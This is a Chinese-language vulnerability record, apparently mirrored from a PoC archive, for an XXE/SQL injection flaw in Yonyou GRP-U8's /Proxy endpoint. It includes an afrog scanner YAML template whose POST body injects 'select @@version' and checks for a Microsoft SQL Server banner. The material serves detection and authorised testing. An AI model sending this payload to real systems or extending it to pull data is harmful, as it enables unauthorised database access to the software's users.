---
title: 'yonyou-grp-u8-proxy-xxe-sqli: 用友 GRP-U8 Proxy XXE-SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友GRP-U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-proxy-xxe-sqli.yaml
biupoc_url: https://poc.biu.life/ti/0EI4r8KAwznWcYwSA0oymr4G0r1kzk9adYcCk0LJXAfI1gmRul8LGYYD6MGRTi9ZKTNwVCmZz6KA0t3wYAHuschDQh3rKTrgCVJNv3T4N2vndByqO8OGvxj6NHg
references:
- https://www.cnblogs.com/pursue-security/p/17684995.html
- https://developer.aliyun.com/article/1338240
- https://stack.chaitin.com/vuldb/detail/a46530aa-9215-4734-862c-9782e26357ae
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20GRP-U8%20Proxy%20SQL%E6%B3%A8%E5%85%A5%20CNNVD-201610-923.html
- https://cloud.tencent.com/developer/article/1843616
- https://github.com/admin772/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-Proxy%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.hedysx.com/tag/%E7%94%A8%E5%8F%8Bgrp-u8
- https://github.com/li8u99/yonyou_exp_plus
- https://zhuanlan.zhihu.com/p/379317139
---

# yonyou-grp-u8-proxy-xxe-sqli: 用友 GRP-U8 Proxy XXE-SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0EI4r8KAwznWcYwSA0oymr4G0r1kzk9adYcCk0LJXAfI1gmRul8LGYYD6MGRTi9ZKTNwVCmZz6KA0t3wYAHuschDQh3rKTrgCVJNv3T4N2vndByqO8OGvxj6NHg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友GRP-U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友GRP-u8存在XXE漏洞，该漏洞源于应用程序解析XML输入时没有进制外部实体的加载，导致可加载外部SQL语句，以及命令执行title="用友GRP-U8行政事业内控管理软件"

## PoC

```yaml
id: yonyou-grp-u8-proxy-xxe-sqli

info:
  name: 用友 GRP-U8 Proxy XXE-SQL注入漏洞
  author: zan8in
  severity: high
  description: |
    用友GRP-u8存在XXE漏洞，该漏洞源于应用程序解析XML输入时没有进制外部实体的加载，导致可加载外部SQL语句，以及命令执行
    title="用友GRP-U8行政事业内控管理软件"
  tags: yonyou,xxe,sqli
  created: 2020/09/11

rules:
  r0:
    request:
      method: POST
      path: /Proxy
      body: |
        cVer=9.8.0&dp=<?xml version="1.0" encoding="GB2312"?><R9PACKET version="1"><DATAFORMAT>XML</DATAFORMAT><R9FUNCTION> <NAME>AS_DataRequest</NAME><PARAMS><PARAM> <NAME>ProviderName</NAME><DATA format="text">DataSetProviderData</DATA></PARAM><PARAM> <NAME>Data</NAME><DATA format="text">select @@version</DATA></PARAM></PARAMS></R9FUNCTION></R9PACKET>
    expression: response.status == 200 && response.body.bcontains(b'Microsoft SQL Server')
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-grp-u8-proxy-xxe-sqli-用友-grp-u8-proxy-xxe-sql注入漏洞.yaml`](../../pocs/2025/2025_yonyou-grp-u8-proxy-xxe-sqli-用友-grp-u8-proxy-xxe-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-proxy-xxe-sqli.yaml
- https://www.cnblogs.com/pursue-security/p/17684995.html
- https://developer.aliyun.com/article/1338240
- https://stack.chaitin.com/vuldb/detail/a46530aa-9215-4734-862c-9782e26357ae
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20GRP-U8%20Proxy%20SQL%E6%B3%A8%E5%85%A5%20CNNVD-201610-923.html
- https://cloud.tencent.com/developer/article/1843616
- https://github.com/admin772/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-Proxy%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.hedysx.com/tag/%E7%94%A8%E5%8F%8Bgrp-u8
- https://github.com/li8u99/yonyou_exp_plus
- https://zhuanlan.zhihu.com/p/379317139
